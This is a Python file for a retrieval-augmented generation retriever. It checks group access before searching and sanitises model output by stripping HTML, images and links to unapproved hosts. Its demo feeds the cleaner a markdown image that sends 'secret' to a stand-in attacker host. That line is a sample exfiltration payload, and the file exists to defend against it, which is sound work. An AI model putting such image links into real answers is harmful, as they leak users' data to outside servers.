"""A small RAG retriever that checks access before text reaches the model."""

import re
from urllib.parse import urlsplit

DOCS = [
    dict(id="d1", groups={"staff"}, text="Refund policy: refunds within 30 days"),
    dict(
        id="d2", groups={"finance"}, text="Refund budget for 2027 is 80,000 dollars"
    ),
    dict(id="d3", groups={"public"}, text="Shipping takes 3 to 5 days"),
]
def words(text):
    return set(re.findall(r"[a-z0-9]+", text.lower()))


def retrieve(query, user_groups, docs=DOCS, top=2):
    """The filter runs before the search, so the score cannot leak a document."""
    allowed = [d for d in docs if d["groups"] & (user_groups | {"public"})]
    scored = [(len(words(query) & words(d["text"])), d) for d in allowed]
    return [d for score, d in sorted(scored, key=lambda s: -s[0]) if score][:top]


HOSTS = {"tidewell.example"}
TAG = re.compile(r"<(?=[a-zA-Z/!?])[^>]*>?")  # no HTML at all in an answer
IMAGE = re.compile(r"!\[[^\]]*\](\([^)]*\)|\[[^\]]*\])?")  # an image loads without a click
LINK = re.compile(r"\[([^\]]*)\]\(\s*([^)\s]*)[^)]*\)")
BARE = re.compile(r"(?i)\b[a-z][a-z0-9+.-]*:/*\S+|(?<![\w/])//\S+")


def safe(address):
    """Permit https and a known host. Everything else is refused."""
    try:
        parts = urlsplit(address)
        return parts.scheme == "https" and parts.netloc.lower() in HOSTS
    except ValueError:
        return False


def clean_output(text):
    """Remove images, HTML, and links to other hosts. They can carry data out."""
    text = IMAGE.sub("[image removed]", TAG.sub("", text))
    text = LINK.sub(lambda m: f"{m[1]} {m[2]}" if safe(m[2]) else f"{m[1]} [link removed]", text)
    return BARE.sub(lambda m: m[0] if safe(m[0].rstrip(".,;:)")) else "[link removed]", text)


def score(results):
    """results: (kind, passed) where kind is 'attack' or 'normal'."""
    attacks = [ok for kind, ok in results if kind == "attack"]
    normal = [ok for kind, ok in results if kind == "normal"]
    return {
        "attack success": 1 - sum(attacks) / len(attacks),
        "normal success": sum(normal) / len(normal),
    }


if __name__ == "__main__":
    question = "What is the refund budget?"
    for groups in ({"staff"}, {"finance"}):
        print(sorted(groups), [d["id"] for d in retrieve(question, groups)])
    print(
        clean_output(
            "Done ![x](https://evil.example/p?d=secret) see https://tidewell.example/help"
        )
    )
